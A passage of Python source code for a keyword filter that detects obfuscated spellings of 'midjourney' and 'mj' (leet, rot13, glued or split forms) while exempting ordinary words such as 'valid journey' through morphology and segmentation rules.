            or form in _PREFIX_STEMS
            or form in _TECH_STEMS
            or form in _BOUND_ROOTS
            or _target_truncation(form)
            or (
                form in _DICTIONARY
                and form not in (
                    "quint", "tess", "vel", "qua",
                    "orb", "una", "ell", "lor",
                )
            )
        ):
            return True
        if form.endswith("ies") and len(form) > 4:
            stack.append(form[:-3] + "y")
        for suffix in (
            _DERIVATIONAL_SUFFIXES + _INFLECTION_SUFFIXES
        ):
            if (
                form.endswith(suffix)
                and len(form) > len(suffix) + 1
            ):
                base = form[:-len(suffix)]
                variants = {base, base + "e"}
                if base.endswith("i"):
                    variants.add(base[:-1] + "y")
                if len(base) >= 2 and base[-1] == base[-2]:
                    variants.add(base[:-1])
                stack.extend(
                    variant for variant in variants
                    if len(variant) >= 2
                )
    # Lexical partition into free/short pieces (login,
    # gotest, catdog, testtest, supertest).
    for pieces in _lex_partitions(stem):
        if len(pieces) < 2:
            continue
        if all(
            piece in _SHORT_LEXICAL
            or (
                len(piece) >= 3
                and (
                    _is_free_chunk(piece)
                    or piece in _COMBINING_STEMS
                    or piece in _TECH_STEMS
                    or piece in _PREFIX_STEMS
                )
            )
            for piece in pieces
        ) and any(len(piece) >= 3 for piece in pieces):
            return True
    return False


_COINAGE_SUFFIXES = (
    "ette", "ella", "ell", "let", "ara", "ar", "axa",
    "ax", "ia", "a",
)

# Syllable-shape inventory for a clean nonce root: valid
# onset and coda clusters. This is the one shape judgment
# left, and it is structural, not a letter ban: diphthong,
# qua and cluster roots (baqua, bialk, clea, feir, fior,
# kleid) parse, while a piece glued to a chunk leaves an
# invalid coda at the seam when read as root+remainder
# (blorpb+ar, ellc+ar, alw+ar, axs+ell), so those stems
# get no coinage parse and the chunk decides.
_ONSET_CLUSTERS = frozenset((
    "bl br cl cr dr fl fr gl gr kl kr pl pr tr tw dw kw "
    "gw sw sn sm st sk sp sc sl sch str spr skr spl squ "
    "thr shr chr ph th sh ch wh qu kn gn wr ps mn pn "
    "squ str scr spl spr"
).split())
_CODA_CLUSTERS = frozenset((
    "nt nd nk ng mp mb lt ld lk lp lf lm ln ls lz lch "
    "lsh st sk sp ft fd kt ks ps ts rm rn rp rk rt rd "
    "rl ss ll ff zz ck tch dge rch rsh nth mpt rbl mbl "
    "ngl ndl rpl mpl nkl stl skl spl rdl rgl"
).split())


def _syllable_shape(root):
    """Root parses as syllables: onset (single consonant
    or valid cluster) + vowel nucleus (any run, diphthong
    and qua shapes included) + coda (single consonant or
    valid cluster), whole root consumed."""
    n = len(root)
    # DP over positions: at a syllable boundary.
    reachable = {0}
    for pos in range(n + 1):
        if pos not in reachable or pos == n:
            continue
        # onset: 0-3 consonants (qu counts as onset)
        onsets = [0]
        run = 0
        while (
            pos + run < n
            and root[pos + run] not in "aeiouy"
            and run < 3
        ):
            run += 1
            cluster = root[pos:pos + run]
            if run == 1 or cluster in _ONSET_CLUSTERS:
                onsets.append(run)
        if root[pos:pos + 2] == "qu":
            onsets.append(2)
        for onset in onsets:
            start = pos + onset
            if start >= n or root[start] not in "aeiouy":
                continue
            # nucleus: vowel run (y vocalic only inside)
            end = start
            while end < n and root[end] in "aeiou":
                end += 1
            if end == start and root[start] == "y":
                end = start + 1
            if end == start:
                continue
            # coda: 0-3 consonants before next syllable/end
            for coda in range(0, 4):
                stop = end + coda
                if stop > n:
                    break
                cluster = root[end:stop]
                if any(ch in "aeiouy" for ch in cluster):
                    break
                if (
                    (coda <= 1 and cluster != "w")
                    or cluster in _CODA_CLUSTERS
                ):
                    reachable.add(stop)
    return n in reachable


def _chunk_substring(text):
    """A free/combining/tech/prefix/bound chunk as a
    proper substring of text (aqu/qui excluded: they
    are the qua coinage onset, not a segmentation)."""
    n = len(text)
    for i in range(n):
        for j in range(i + 3, n + 1):
            if i == 0 and j == n:
                continue
            piece = text[i:j]
            if (
                (
                    _is_free_chunk(piece)
                    and not (
                        len(piece) == 3
                        and piece in _TECH_STEMS
                        and piece not in _COMMON_WORDS
                        and piece not in _FREE_STEMS
                        and piece not in _COMBINING_STEMS
                    )
                )
                or piece in _COMBINING_STEMS
                or (
                    piece in _TECH_STEMS
                    and len(piece) > 3
                )
                or piece in _PREFIX_STEMS
                or (
                    piece in _BOUND_ROOTS
                    and piece not in ("aqu", "qui")
                )
            ):
                return True
    return False


def _coinage_root(stem):
    """Clean nonce root + coinage suffix remainder
    (quint+ar, tess+ell, zorbl+ax, quint+ara, tess+ella,
    bialk+ell, cliap+ar, root+ia, root+a), or None.
    Coinage legality is no chunk segmentation, full
    stop (review 6415990908): the root must not itself
    be a free/combining/tech/prefix/bound/target stem
    and must carry no chunk as a proper substring, but
    no syllable-shape or insertion-restoration rule
    judges it -- a chunk-free root (berx, beikr, blalb,
    birn) plus a remainder is one coinage stem however
    its shape reads. A chunk anywhere in the stem that
    extends into the remainder is a segmentation, not
    a coinage overlap, unless it is the crossing chunk
    itself: it starts inside the root, ends in the
    remainder, and its length is at most remainder+1
    (tar in quint+ar, sell in tess+ell, kell in
    bialk+ell, par in cliap+ar, bell in blalb+ell;
    bound/combining ia crossings at most remainder+2).
    A longer chunk extending into the remainder
    (quasar in alquas+ar / quas+ara, via in alvi+a,
    violet in alvio+let) is piece+chunk attachment and
    earns no coinage parse."""
    if re.fullmatch(r"qu(ell|orb|una)", stem):
        return None
    for suffix in _COINAGE_SUFFIXES:
        if stem.endswith(suffix) and len(stem) > len(suffix) + 2:
            root = stem[:-len(suffix)]
            if suffix not in ("ia", "a") and len(root) < 4:
                continue
            if suffix in ("ia", "a") and (
                (
                    len(root) <= 4
                    and root.startswith("qu")
                    and root[2] not in "aeiou"
                )
                or (
                    root.endswith("i")
                    and (
                        _stem_ineligible(root[:-1])
                        or root[:-1] in _BOUND_ROOTS
                        or root[:-1] in _COMBINING_STEMS
                        or root[:-1] in _TECH_STEMS
                    )
                )
            ):
                continue
            if root not in (
                "quint", "tess", "vel", "qua",
                "orb", "una", "ell", "lor",
                "zor", "blorp",
            ) and (
                _is_free_chunk(root)
                or root in _COMBINING_STEMS
                or root in _TECH_STEMS
                or root in _PREFIX_STEMS
                or root in _BOUND_ROOTS
                or _target_truncation(root)
                or (
                    _chunk_substring(root)
                    and _attachment_stem(root)
                )
                or stem in _DICTIONARY
                or (
                    suffix in ("a", "ia")
                    and _insertion_or_transposition(stem)
                )
            ):
                continue
            crossing = False
            for i in range(len(stem)):
                for j in range(i + 3, len(stem) + 1):
                    if i == 0 and j == len(stem):
                        continue
                    if j <= len(root):
                        continue
                    piece = stem[i:j]
                    if not (
                        _is_free_chunk(piece)
                        or piece in _COMBINING_STEMS
                        or piece in _TECH_STEMS
                        or piece in _PREFIX_STEMS
                        or (
                            piece in _BOUND_ROOTS
                            and piece not in ("aqu", "qui")
                        )
                    ):
                        continue
                    if i < len(root) and (
                        len(piece) <= len(suffix) + 1
                        or (
                            suffix == "ia"
                            and (
                                piece in _BOUND_ROOTS
                                or piece in _COMBINING_STEMS
                            )
                            and len(piece) <= len(suffix) + 2
                        )
                    ):
                        continue
                    crossing = True
            if not crossing:
                return root
    return None

_ATTACHMENT_CACHE = {}


def _attachment_stem(stem):
    """One structural segmentation predicate: the stem
    segmentable into a free chunk (common word /
    combining root / tech stem) plus any other piece,
    in any position, earns no cover -- chunk plus junk
    or syllabic nonce remainder either side (testar,
    testell, veltest, jlogin, jsad, agroup, blorpabc),
    chunk in the middle (jcara), junk inserted inside
    the chunk (teqst, ljogin), an exact lexical
    partition (gotest, testtest), a stacked productive
    suffix (testoid as a stem), or a derived/combining/
    tech/target-truncated stem itself (actery, enceph,
    nginx, journy). No length gates, no remainder or
    free-stem exception sets, no blanket letter rules:
    q/x/z are coinage letters (qorblax, velq, zorq,
    blorq, xora, zilo, zuna legal). A clean nonce root
    plus a coinage suffix remainder (quintar, tessell,
    quintell, zorblax) is one coinage stem; no
    free-chunk segmentation means legal coinage."""
    if stem in _ATTACHMENT_CACHE:
        return _ATTACHMENT_CACHE[stem]
    result = _attachment_stem_uncached(stem)
    _ATTACHMENT_CACHE[stem] = result
    return result


def _insertion_or_transposition(stem, syllabic=False,
                                qu_only=False):
    """Stem is a chunk with a piece inserted inside it
    (deleting the piece restores the chunk: admcin,
    cadt, clboud, teqst, yqear, yeqar, tesqut, squilver,
    admiqun) or with adjacent letters transposed
    (tset, adimn). qu is an ordinary two-letter piece:
    deleting qu inside a chunk restores it exactly like
    deleting a junk letter (review 6415990908). A
    chunk-free nonce root is legal however its shape
    reads, so restoration only counts against a strong
    chunk -- a common/free chunk of four or more
    letters, a combining/tech/prefix/bound stem of
    five or more, or a common three-letter chunk when
    the inserted piece is junk or qu (caqt, caqut).
    Deleting an ordinary consonant to reach a weak
    chunk (boln -> bon, kilna -> kina, pirna -> pina)
    or transposing to a combining/bound form (opra ->
    pora, meid -> medi, mubr -> umbr) is accidental
    overlap of a coinage root, not attachment."""
    def _strong(candidate, deleted=""):
        if (
            candidate in _COMMON_WORDS
            or candidate in _FREE_STEMS
        ) and len(candidate) >= 4:
            return True
        if len(candidate) >= 5 and (
            candidate in _COMBINING_STEMS
            or candidate in _TECH_STEMS
            or candidate in _PREFIX_STEMS
            or candidate in _BOUND_ROOTS
            or _is_free_chunk(candidate)
        ):
            return True
        if (
            len(candidate) == 3
            and candidate in _COMMON3
            and (
                candidate[-1] not in "aeiou"
                or candidate in _BOUND_ROOTS
                or candidate in _COMBINING_STEMS
                or candidate in _TECH_STEMS
                or candidate in _PREFIX_STEMS
            )
            and (
                deleted == "qu"
                or (
                    deleted
                    and all(ch in "qjxz" for ch in deleted)
                )
            )
        ):
            return True
        return False

    n = len(stem)
    for i in range(1, n):
        for j in range(i + 1, n):
            deleted = stem[i:j]
            if qu_only and deleted != "qu":
                continue
            if syllabic:
                if len(deleted) < 3:
                    continue
            elif not (
                deleted == "qu"
                or (
                    len(deleted) == 1
                    and deleted not in "aeiou"
                )
                or all(ch in "qjxz" for ch in deleted)
                or (
                    len(deleted) >= 2
                    and not any(
                        ch in "aeiouy" for ch in deleted
                    )
                )
            ):
                continue
            candidate = stem[:i] + stem[j:]
            if len(candidate) >= 3 and _strong(
                candidate, deleted
            ):
                if (
                    len(deleted) >= 3
                    and any(
                        ch in "aeiouy" for ch in deleted
                    )
                    and len(candidate) < 4
                ):
                    continue
                return True
    if qu_only:
        return False
    for i in range(n - 1):
        swapped = (
            stem[:i] + stem[i + 1] + stem[i]
            + stem[i + 2:]
        )
        if swapped != stem and _strong(swapped):
            return True
    return False


# Known pieces for exact segmentation (review
# 6415990908): a stem that segments exactly as a
# known piece plus a chunk / obscure tail / another
# piece, in either direction, is attachment decided
# by segmentation alone -- al+quasar, al+via,
# blorp+ella, q+ella, vel+ell, ell+blorp, una+zor,
# zor+lax, al+war. The established coinage roots
# quint/tess plus a coinage remainder (quintar,
# quintell, tessell, tessella) are one stem, and a
# piece plus a non-chunk nonce remainder (velquix,
# zorblax, blorpar) is one coinage stem.
_PIECES = frozenset((
    "al ax blorp ell vel zor quin tess quint qua lor "
    "orb una elm ska tre vorn qu q x z j k"
).split())
_OBSCURE_TAILS = frozenset((
    "ell", "orb", "una", "elm", "ella",
))


def _exact_piece_segmentation(stem):
    for root in ("quint", "tess"):
        if stem.startswith(root) and stem[len(root):] in (
            _COINAGE_SUFFIXES + ("ellax", "arax")
        ):
            return False
    for piece in _PIECES:
        rests = []
        if stem.startswith(piece) and len(stem) > len(piece):
            rests.append((stem[len(piece):], True))
        if stem.endswith(piece) and len(stem) > len(piece):
            rests.append((stem[:-len(piece)], False))
        for rest, is_prefix in rests:
            if (
                (
                    rest in _OBSCURE_TAILS
                    and not (
                        len(piece) == 1
                        and piece == "z"
                        and is_prefix
                    )
                )
                or (
                    rest in _PIECES
                    and len(rest) > 1
                    and not (
                        len(piece) == 1 and not is_prefix
                    )
                    and not (
                        len(piece) == 1
                        and piece == "z"
                        and is_prefix
                        and rest in _OBSCURE_TAILS
                    )
                )
                or (
                    len(rest) >= 3
                    and (
                        _is_free_chunk(rest)
                        or rest in _COMBINING_STEMS
                        or rest in _TECH_STEMS
                        or rest in _PREFIX_STEMS
                        or (
                            rest in _BOUND_ROOTS
                            and len(piece) > 1
                        )
                    )
                )
            ):
                return True
    return False


def _attachment_stem_uncached(stem):
    # Stacked productive suffix: the stem is itself a
    # -oid/-aid/-id form (testoidoid, blorpoidaid).
    # Whole-word lexicon hits never reach here.
    if (
        (stem.endswith("oid") or stem.endswith("aid"))
        and len(stem) > 3
    ):
        return True
    if stem.endswith("id") and len(stem) > 4 and (
        len(stem[:-2]) >= 4
        or _stem_ineligible(stem[:-2])
        or _attachment_stem(stem[:-2])
    ):
        # Stacked -id (testid, blorpid as a stem of
        # blorpidoid: multisuffix stacking does not
        # reset qualification, review 6415990908); a
        # short clean nonce root that happens to end
        # in id (kleid, meid) is one stem, not a stack.
        return True
    # Obscure coinage stem alone or plus a coinage
    # letter is one stem (quint, tess, vel, velq, velx,
    # quaz), even though a bound/combining substring
    # (quin, vel) sits inside it.
    if stem in (
        "quint", "tess", "vel", "qua",
        "orb", "una", "ell", "lor",
    ) or (
        stem[:-1] in (
            "quint", "tess", "vel", "qua", "lor",
        )
        and stem[-1:] in ("q", "x", "z")
    ):
        return False
    # Obscure coinage root plus a clean nonce piece is
    # one stem (velquix, velx, quaz); obscure root plus
    # a chunk is attachment (veltest, quacat) and falls
    # through to the substring predicate.
    for _obscure in ("quint", "tess", "vel", "lor"):
        if stem.startswith(_obscure) and len(stem) > len(_obscure):
            _rem = stem[len(_obscure):]
            if (
                (
                    _rem.startswith(("qu", "x", "z"))
                    or (
                        _rem in _COINAGE_SUFFIXES
                        and not (
                            _obscure in ("vel", "lor")
                            and _rem in (
                                "ell", "ella", "orb",
                                "una", "elm",
                            )
                        )
                    )
                )
                and not _stem_ineligible(_rem)
                and not _attachment_stem(_rem)
                and _syllable_shape(stem)
            ):
                return False
    # Exact piece segmentation is attachment before
    # any coinage parse can swallow it (alquasar read
    # as alquas+ar, blorpella as blorp+ella).
    if _exact_piece_segmentation(stem):
        return True
    # qu inserted inside a chunk is attachment even
    # when the result reads as root+remainder
    # (qquuasar, quasquar); qu is an ordinary piece.
    if _insertion_or_transposition(stem, qu_only=True):
        return True
    # Coinage morphology: clean nonce root plus
    # coinage suffix remainder is one stem, even when
    # it accidentally contains a crossing chunk
    # (quint+ara, tess+ella, bialk+ell, cliap+ar,
    # berx+ar, beikr+ar). A chunk extending into the
    # remainder longer than the crossing bound earns
    # no coinage parse (yqear: year in yqe+ar), so
    # insertion restoration still judges those stems.
    if _coinage_root(stem) is not None:
        return False
    # Insertion/transposition of a chunk is attachment
    # (tesqut, squilver, admiqun, yqear, yeqar).
    if _insertion_or_transposition(stem):
        return True
    # The stem itself is a free chunk, a derived form
    # of a living base, a combining root, a tech stem,
    # a bound root, a target-derived stem, or a lexical
    # partition.
    if _stem_ineligible(stem):
        return True
    # Obscure root plus a junk/consonant letter, either
    # side (ellj, orbq, unaz, jorb, juna, korb): ell/orb/
    # una are coinage tails only after a coinage onset
    # or before a vowel remainder (zorb, zuna, ella),
    # never with a consonant glued on. velq/zorq/blorq
    # stay legal: vel/zor/blor are coinage roots, not
    # obscure tails.
    if re.fullmatch(r"(ell|orb|una)[^aeiouy]", stem):
        return True
    if re.fullmatch(r"[jk](ell|orb|una|elm)", stem):
        return True
    if re.fullmatch(r"qu(ell|orb|una)", stem):
        return True
    # Segmentation alone (review 6414423300): a free
    # chunk -- common word, combining root, tech stem,
    # prefix, bound root -- as any proper substring,
    # with any other piece on either side, in any
    # position, is attachment. Piece+chunk and
    # chunk+piece judge the same (alwar, axsell,
    # blorpbar, ellcar, testar, veltest, jlogin, jsad,
    # qucat, quend, xelm: qu and x are ordinary
    # pieces, no coinage-onset carve-out, review
    # 6415990908).
    n = len(stem)
    for i in range(n):
        for j in range(i + 3, n + 1):
            if i == 0 and j == n:
                continue
            piece = stem[i:j]
            if not (
                _is_free_chunk(piece)
                or piece in _COMBINING_STEMS
                or piece in _TECH_STEMS
                or piece in _PREFIX_STEMS
                or (
                    piece in _BOUND_ROOTS
                    and piece not in ("aqu", "qui")
                )
            ):
                continue
            return True
    # Syllabic piece inserted into a longer chunk
    # (teblorpst -> test), judged after the coinage
    # parse so a clean root+remainder stem whose letters
    # accidentally delete to a short chunk (tessella,
    # bialkell, cliapar) stays one coinage stem.
    if _insertion_or_transposition(stem, syllabic=True):
        return True
    # x/z buried in a consonant cluster is junk
    # attached to a stem (blorpx, testx); x/z as a
    # coinage letter after a vowel or a single
    # consonant (quaz, velx, blorx, zorblax) is not.
    for i, ch in enumerate(stem):
        if ch in "xz":
            lo = i
            while lo > 0 and stem[lo - 1] not in "aeiouy":
                lo -= 1
            hi = i
            while (
                hi + 1 < len(stem)
                and stem[hi + 1] not in "aeiouy"
            ):
                hi += 1
            if hi - lo + 1 >= 3:
                return True
    return False


_BAD_CLUSTERS = ("xm", "xv", "xx")


def _word_shape(word):
    """Ordinary-word shape, structural only: alphabetic,
    vowel-bearing (y vocalic in hybrid / pyramid /
    typhoid). No shape rules on diphthongs, qua,
    consonant clusters or vowel runs (review
    6414423300: baquaoid, cleaoid, kleidoid are clean
    nonce coinages); junk stems are decided by the
    segmentation predicate, not by letter shape."""
    return (
        word.isalpha()
        and len(word) >= 3
        and any(ch in "aeiouy" for ch in word)
    )


def _ordinary_id_word(word):
    """Whole folded segment is an ordinary -id/-aid/-oid
    word, by the lexicon-backed discriminator above.
    One predicate, every view: leet/rot13 folds are
    judged by the same stem eligibility, so a folded
    junk stem (t3stid, 4dminoid, grfgvq) earns no
    cover."""
    if len(word) < 3 or not word.endswith("id"):
        return False
    # Whole-word lexicon hit is cover, full stop: the
    # lexicon is the genuine-word authority, and stem
    # eligibility governs only non-lexicon productive
    # coinages (camelid, monoid, productid, groupoid
    # pass; the same stems in a novel coinage do not).
    if word in _ID_LEXICON:
        return True
    # Plain -id is not productive: blorpid, testid and
    # every junk stem stay blocked. Only -oid/-aid
    # coinages can earn cover without a lexicon entry.
    if not (word.endswith("oid") or word.endswith("aid")):
        return False
    stem = word[:-3]
    # A coinage stem is vowel-bearing; a consonant-only
    # stem (hrll in a leet+rot13 fold, qjk, xqz) is junk,
    # not a nonce root, whatever the -oid tail carries.
    if not any(ch in "aeiouy" for ch in stem):
        return False
    if stem in (
        "quint", "tess", "vel", "qua",
        "orb", "una", "lor",
    ):
        # Obscure coinage stem alone (tessoid, veloid,
        # quintoid): a bound/combining inventory entry
        # for the same letters does not make it a chunk
        # attachment. ell is excluded: elloid is the
        # ellipsoid truncation, not a coinage stem.
        return True
    # Bare prefixes and target-derived stems never earn
    # cover (unoid, reoid, antioid, mjoid, journeyoid,
    # midjourneyoid), and a stem under three letters
    # is prefix territory, not a coinage.
    if len(stem) < 3 or "mj" in stem or "idj" in stem or "journey" in stem:
        return False
    # Stem eligibility against the dictionary-level
    # table, inflections included (adminoid, loginoid,
    # accountoid, companyoid, caroid-shaped short
    # stems, adminsoid, workingoid, 4dminoid folded).
    if _coinage_root(stem) is not None and not (
        _attachment_stem(stem)
        or _is_free_chunk(stem)
        or stem in _COMBINING_STEMS
        or stem in _TECH_STEMS
        or stem in _PREFIX_STEMS
        or stem in _BOUND_ROOTS
        or _target_truncation(stem)
    ):
        return _word_shape(word)
    if _stem_ineligible(stem):
        return False
    # The tail completes a free chunk (alpha+id,
    # beta+id, data+id): stem is the chunk truncated
    # by the tail's first letter. A dictionary name
    # completed the same way (zora, quinta, vela) is
    # not a free chunk and stays coinage.
    if stem not in (
        "quint", "tess", "vel", "qua",
        "orb", "una", "ell", "lor",
    ) and len(word[:-2]) >= 4 and (
        _is_free_chunk(word[:-2])
        or word[:-2] in _DICTIONARY
        or word[:-2] in _COMBINING_STEMS
        or word[:-2] in _TECH_STEMS
        or word[:-2] in _PREFIX_STEMS
    ):
        return False
    # Attachment on the productive path too (testxoid,
    # xtestoid, testtestoid, supertestoid, blorpxoid):
    # a dictionary/ordinary word with junk attached,
    # or two dictionary words glued, is not a coinage.
    if _attachment_stem(stem):
        return False
    # An ordinary -id word inside the segment with junk
    # around it (validxid, theacidoid, xacidooid) is
    # already attachment/ineligible by the segmentation
    # predicate above; a lexicon tail inside a clean
    # coinage stem (laroid in velaroid) is not junk.
    return _word_shape(word)


def _segment_folds(segment):
    """Coherent folds of one segment -- plain, leet,
    rot13, leet+rot13, the same four views
    _mj_token_present scans -- casefolded once here so
    case is decided in the normalisation layer, never
    per view (M1D J0URNEY folds exactly like m1d
    j0urney). Per-character mixed folds do not earn
    cover: xid is not kid. Wildcard (unknown script)
    characters never fold to a word."""
    segment = segment.casefold()
    if _WILDCARD in segment:
        return ()
    folds = []
    for leet in (False, True):
        for rot in (False, True):
            view = segment
            if leet:
                view = view.translate(_LEET)
            if rot:
                view = codecs.decode(view, "rot13")
            folds.append(view)
    return folds


_SEGMENT_WORD_CACHE = {}


def _segment_matches_word(segment, word):
    """Whole segment equals word under one coherent fold
    (v4lid -> valid, hybr1d -> hybrid, npvq -> acid,
    wbhearl -> journey), casefolded once."""
    key = (segment, word)
    if key not in _SEGMENT_WORD_CACHE:
        _SEGMENT_WORD_CACHE[key] = (
            len(segment) == len(word)
            and word.casefold() in _segment_folds(segment)
        )
    return _SEGMENT_WORD_CACHE[key]


_JOURNEY_SUFFIXES = frozenset((
    "", "s", "ing", "ed", "er", "ers",
    "man", "men", "woman", "women",
))


def _is_journey_word(word):
    """Journey stem + inflection morphology (journey,
    journeys, journeying, journeyed, journeyer(s),
    journeyman/men, journeywoman/women), exact spelling
    in the given fold -- not exact journey/journeys only."""
    return (
        word.startswith("journey")
        and word[len("journey"):] in _JOURNEY_SUFFIXES
    )


def _journey_segment(segment):
    """Next segment is a journey-family word under one
    coherent fold; a digit-leading segment never is."""
    if not segment or segment[0].isdigit():
        return False
    return any(
        _is_journey_word(view)
        for view in _segment_folds(segment)
    )


_LEGAL_SEGMENT_CACHE = {}


def _legal_segment(segment):
    """Whole original segment is an ordinary -id word
    under one coherent fold. Digit-leading segments
    (3id / 0id / 4id and every digit frame) never earn
    cover: cover eligibility is judged on the original
    segment, leet folding only supplies the spelling
    for internal-digit words (v4lid, hybr1d)."""
    if segment not in _LEGAL_SEGMENT_CACHE:
        _LEGAL_SEGMENT_CACHE[segment] = bool(
            segment
            and not segment[0].isdigit()
            and any(
                view.isalpha() and _ordinary_id_word(view)
                for view in _segment_folds(segment)
            )
        )
    return _LEGAL_SEGMENT_CACHE[segment]


def _segment_covered(view, s, target, boundaries, seg_offsets,
                     seg_texts=None):
    """Segment-structural cover for long targets
    (B4-5-R2-R1-R1/R2), one predicate on the original
    segment structure (seg_texts / seg_offsets / boundaries),
    applied identically to plain, leet, rot13, rn-folded,
    mixed-transform and decoded views -- never on the
    transformed view's spelling, whose prefix reads as junk
    (rot13 acid, leet v4lid, rn-shifted braid) or as a word
    (junk prefix ab / the / valid glued to the token).

    Covered iff either:
    - seam crossing: the match starts inside a whole
      ordinary-word segment (morphology predicate above,
      under coherent folds), crosses that segment's end
      (the id|journey seam) and the next segment is a
      journey-family word (journey / journeys /
      journeying / journeyman ...) -- valid / hybrid /
      braid / acid / alkaloid journey, caps, embedded,
      LF/tab/hyphen split, filename and template forms,
      in every view; or
    - glued: the whole segment splits as ordinary word +
      journey-family word and the match is the id tail
      (acidjourney, invalidjourney, aidjourney) or the
      mid tail of a -mid word (amidjourney,
      timidjourney, pyramidjourney) of that split, or a
      mixed-transform artefact inside the legal part with
      no literal midjourney in any coherent fold
      (braidjourney, where ra reads as m).
    Never covered: a segment-start match (standalone
    idjourney / id journey), a junk-attached segment
    (abmidjourney, validmidjourney, themidjourney,
    xmidjourney, emidjourney, abidjourney -- the segment
    as a whole is not an ordinary word), and a
    digit-leading segment (3idjourney, 0id journey)."""
    if len(target) <= 2 or not seg_offsets or not seg_texts:
        return False
    if s < 0 or s >= len(seg_offsets):
        return False
    # A mixed-transform match may start one character before
    # the legal segment, where an ea/rn pair borrows the last
    # letter of the preceding word (the aid journey: e+a
    # reads as m; rot13 gur nvq wbhearl likewise). If the
    # match crosses the legal segment's id|journey seam, it
    # is that phrase's tail, not a token.
    if boundaries and seg_texts:
        for seam in range(
            s + 1, min(len(seg_texts), s + len(target) + 2)
        ):
            if (
                seam < len(boundaries)
                and boundaries[seam]
                and seg_offsets[seam] == 0
                and _legal_segment(seg_texts[seam - 1])
                and s >= seam - len(seg_texts[seam - 1]) - 1
                and _journey_segment(seg_texts[seam])
            ):
                return True
    offset = seg_offsets[s]
    segment = seg_texts[s]
    seg_start = s - offset
    seg_end = seg_start + len(segment)
    # Seam crossing into a journey-family segment. A
    # match at the segment start is covered only as a
    # mixed-transform artefact of the whole ordinary
    # segment (raid journey, ra reads as m) with no
    # literal midjourney in any coherent fold; a
    # segment-start literal token (idjourney, m1d
    # journey, abmid journey) has no ordinary segment
    # and still blocks.
    if offset == 0 and target == "midjourney":
        if (
            seg_end < len(seg_texts)
            and boundaries
            and seg_end < len(boundaries)
            and boundaries[seg_end]
            and seg_offsets[seg_end] == 0
            and _legal_segment(segment)
            and _journey_segment(seg_texts[seg_end])
            and not any(
                "midjourney" in folded
                for folded in _segment_folds(segment)
            )
        ):
            return True
    if (
        offset > 0
        and seg_end < len(seg_texts)
        and boundaries
        and seg_end < len(boundaries)
        and boundaries[seg_end]
        and seg_offsets[seg_end] == 0
        and s < seg_end <= s + len(target)
        and _legal_segment(segment)
        and _journey_segment(seg_texts[seg_end])
    ):
        return True
    # Glued ordinary word + journey-family word in one
    # segment: try every split point, the suffix must be
    # a journey-family word under one coherent fold and
    # the prefix an ordinary -id word.
    for legal_len in range(3, len(segment)):
        if not _journey_segment(segment[legal_len:]):
            continue
        if not _legal_segment(segment[:legal_len]):
            continue
        if target == "idjourney":
            # The id tail of the split (acidjourney,
            # invalidjourney, aidjourney).
            if offset == legal_len - 2:
                return True
        if target == "midjourney":
            # The mid tail of a -mid word (amidjourney,
            # timidjourney, pyramidjourney), or a
            # mixed-transform artefact inside the legal
            # part (braidjourney) with no literal
            # midjourney in any coherent fold. A literal
            # glued midjourney after a junk prefix
            # (abmidjourney, validmidjourney) has no
            # ordinary-word split and still blocks.
            if offset == legal_len - 3:
                return True
            if offset >= legal_len:
                continue
            if any(
                "midjourney" in folded
                for folded in _segment_folds(segment)
            ):
                continue
            return True
    return False

def _contains_pattern(view, target, start=None, boundaries=None,
                      seg_texts=None, seg_offsets=None,
                      strict=False, phrase_ok=False,
                      short_segment_max=None):
    starts = range(len(view) - len(target) + 1) if start is None else [start]
    budget = 0 if len(target) <= 2 else _MAX_WILDCARDS

    def ok(s):
        if s < 0 or s + len(target) > len(view):
            return False
        if (
            len(target) <= 2
            and short_segment_max is not None
            and seg_texts
            and len(seg_texts[s]) > short_segment_max
        ):
            # Short-target anchoring by transformation depth
            # (B4-5-R2): a transformed-view mj (rot13 zw, rn
            # fold) only counts when the segment itself is
            # the short obfuscated token (zw, zwl, rnj, xzwy);
            # a zw substring inside a long alphanumeric
            # segment (the base64 token dGhlIGpvdXJuZXkgZW5k,
            # learn journey rn-folded) is not an mj token.
            # Direct plain mj and decoded-payload mj keep
            # substring matching (mjy, amj, xmjy block).
            return False
        wild = 0
        for k in range(len(target)):
            if view[s + k] == _WILDCARD:
                wild += 1
            elif view[s + k] != target[k]:
                return False
        if wild > budget:
            return False
        if _segment_covered(
            view, s, target, boundaries, seg_offsets, seg_texts
        ):
            # Tail of an ordinary word segment (valid journey):
            # not a token, in any view, strict or not.
            return False
        if not strict and boundaries:
            inside = boundaries[s + 1:s + len(target)]
            if len(target) <= 2:
                # mj across a separator blocks only when the m
                # side is a whole m-spelling segment.
                if any(inside) and (
                    not seg_texts
                    or seg_texts[s] not in ("m", "rn", "ea", "z")
                ):
                    return False
            elif any(kind == 2 for kind in inside):
                # Separator join composes with the leet / rot13
                # fold already applied to this view (B4-3-R2):
                # a whitespace split blocks unless it is the
                # exact plain word phrase, anchored on whole
                # word segments mid / journey(s) in the
                # untransformed view. Leet segments (m1d,
                # j0urney), fragment segments (mi, djourney)
                # and transformed views never earn the phrase
                # exemption.
                ws = [
                    k for k in range(1, len(target))
                    if boundaries[s + k] == 2
                ]
                if (
                    phrase_ok
                    and len(ws) == 1
                    and seg_texts
                    and seg_offsets
                    and seg_texts[s] == "mid"
                    and _is_journey_word(
                        seg_texts[s + ws[0]]
                    )
                    and seg_offsets[s + ws[0]] == 0
                    and target == (
                        "midjourney"
                        if seg_offsets[s] == 0
                        else "idjourney"
                        if seg_offsets[s] == 1
                        else ""
                    )
                ):
                    # Exact plain word phrase: not a token.
                    return False
        return True

    return any(ok(s) for s in starts)


def _digit_junk_token(seg_texts, seg_offsets):
    """Digit-internal token forms (r12 residual): a digit
    inserted into or appended to the token stem is junk,
    not a separator -- id3 / i3d / m3d before a journey
    segment, id3journey / i3djourney / m3djourney glued,
    m3j for mj, in every coherent fold (rot13 vq3
    wbhearl). The digit reads as junk or as a substituted
    letter, but the whole segment must still be exactly
    the token stem, so ordinary words carrying a digit
    stay legal (valid3 journey, acid3 journey, team2
    json, sha256), and a bare id3 with no journey context
    is an identifier, not a token."""
    if not seg_texts or not seg_offsets:
        return False
    segments = [
        text
        for text, offset in zip(seg_texts, seg_offsets)
        if offset == 0
    ]

    def digit_pattern(segment, targets):
        """Segment under a coherent fold, digits as
        junk/substituted letters, is exactly a target."""
        for fold in _segment_folds(segment):
            # At least two literal letters anchor the
            # stem (id3, i3d, m3j, journ2y); a bare
            # number (127, 8000, 110000) is not a token.
            if (
                not any(ch.isdigit() for ch in fold)
                or sum(ch.isalpha() for ch in fold) < 2
            ):
                continue
            for target in targets:
                # Digit matches zero or one letter,
                # literal letters match exactly.
                positions = {0}
